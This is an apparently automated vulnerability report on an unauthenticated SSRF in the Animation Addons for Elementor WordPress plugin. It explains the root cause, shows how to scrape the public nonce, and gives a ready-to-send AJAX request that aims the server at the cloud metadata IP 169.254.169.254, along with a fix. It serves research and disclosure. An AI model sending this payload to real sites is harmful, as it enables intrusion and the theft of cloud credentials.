# Animation Addons for Elementor ≤ 2.7.1 — Unauthenticated SSRF (CWE-918)

- **Plugin:** Animation Addons for Elementor – GSAP Motion Elementor Addons & Website Templates (`animation-addons-for-elementor`), free/lite
- **Version tested:** 2.7.1 (latest at time of test) — Elementor 4.2.0, WordPress 7.0.1, PHP 8.3
- **Class:** Server-Side Request Forgery (SSRF), **unauthenticated**
- **KB id:** `b80d09faadf14159` · **Status:** Confirmed (engine3 dynamic, local Docker)
- **CVSS 3.1 (proposed):** `AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N` ≈ **8.5 (High)** (blind, partially reflected on 4xx)

## Summary
The unauthenticated AJAX action `wcf_mailchimp_ajax` lets a logged-out visitor make the server
issue arbitrary outbound HTTP requests to any host. The Mailchimp "datacenter" is parsed from a
**request-supplied** API key with no validation and interpolated straight into the request URL.

## Root cause
`widgets/mailchimp/mailchimp-api.php`
```php
private static function dc_from_key($api_key) {
    $parts = explode('-', (string) $api_key);
    return $parts[1] ?? null;                 // <-- no validation of the datacenter
}
...
$url = "https://{$dc}.api.mailchimp.com/3.0/lists/".trim($list_id)."/merge-fields?count=100";
$res = self::request('GET', $url, $api_key);  // request() -> wp_remote_request($url) (no host allowlist)
```
`sanitize_text_field()` preserves `/`, `.`, `:`, `#`, so an API key like
`x-169.254.169.254/latest#` yields `$dc = "169.254.169.254/latest#"` and a request whose **host is
`169.254.169.254`** (everything after `#` is a URL fragment).

## Reachability (why it is unauthenticated)
- `inc/ajax-handler.php`: `add_action('wp_ajax_nopriv_wcf_mailchimp_ajax', ... 'mailchimp_prepare_ajax')`
  → `Mailchimp_Api::insert_subscriber_to_mailchimp($subscriber)`.
- The API key is read from `$_POST['key']` (base64, `w1c2f` stripped) — fully attacker-controlled.
- The **only** gate is `wp_verify_nonce($nonce, 'wcf-addons-frontend')`. That nonce is minted for
  **every frontend visitor** in `class-plugin.php` (`widget_scripts()` on `wp_enqueue_scripts`):
  `'_wpnonce' => wp_create_nonce('wcf-addons-frontend')`, localized as `WCF_ADDONS_JS._wpnonce`.
  A logged-out attacker simply reads it from any page's HTML → a WordPress nonce is a CSRF token,
  **not** authorization for an anonymous caller.

## Dynamic confirmation (local Docker, no third party contacted)
A temporary `pre_http_request` mu-plugin intercepted (and faked) all outbound HTTP, logging the URL
the plugin was about to fetch. Request sent **with no cookies**, using the nonce scraped from the
anonymous homepage (`_wpnonce=1b107dc9e1`):
```
POST /wp-admin/admin-ajax.php
action=wcf_mailchimp_ajax
nonce=1b107dc9e1
subscriber_info=email=attacker@example.com
key=eC0xNjkuMjU0LjE2OS4yNTQvbGF0ZXN0Iw==      # base64('x-169.254.169.254/latest#')
listId=abc123
```
Intercept log:
```
GET  https://169.254.169.254/latest#.api.mailchimp.com/3.0/lists/abc123/merge-fields?count=100
PUT  https://169.254.169.254/latest#.api.mailchimp.com/3.0/lists/abc123/members/<md5(email)>
```
Host `169.254.169.254` (cloud-metadata IP) is fully attacker-controlled. Confirmed.

## Impact
Blind SSRF (response partially reflected on 4xx via the returned `body`): reach internal services,
cloud metadata (`169.254.169.254`), and other non-routable hosts from the server. The same
unvalidated `dc` also flows through `get_mailchimp_lists()` / `get_form_fields()` (editor-nonce
gated), which additionally `update_option('aae_mailchimp_api', $api)` (arbitrary option write).

## Fix
Validate the datacenter against the strict Mailchimp format before use:
```php
$dc = $parts[1] ?? null;
return (is_string($dc) && preg_match('/^[a-z]{2}\d{1,3}$/', $dc)) ? $dc : null;
```
(Additionally: don't derive/store the API key from an unauthenticated request; require a capability
for the editor-only list handlers.)

## CVE due-diligence (engine6)
No SSRF/Mailchimp advisory exists for this plugin. Its published CVEs are unrelated:
CVE-2025-1639 (Pro ≤1.6 arbitrary plugin install), CVE-2024-12340 (≤1.1.6 info exposure),
CVE-2025-8444 / CVE-2026-15299 (stored XSS). The Mailchimp *API-key-disclosure* issues
(Essential Addons CVE-2023-3779, Royal Elementor) are a different bug in different plugins; SSRF
CVEs (ElementsCSS CVE-2025-31796, The Pack, Magical Addons) confirm the class is accepted but are
other plugins. Version 2.7.1 is the latest → no prior patch to diff. **Verdict: probably_new**
(search-depth; human confirmation required before disclosure).

## Disclosure
Local research finding only. Responsible-disclosure to the vendor requires user approval (not yet performed).
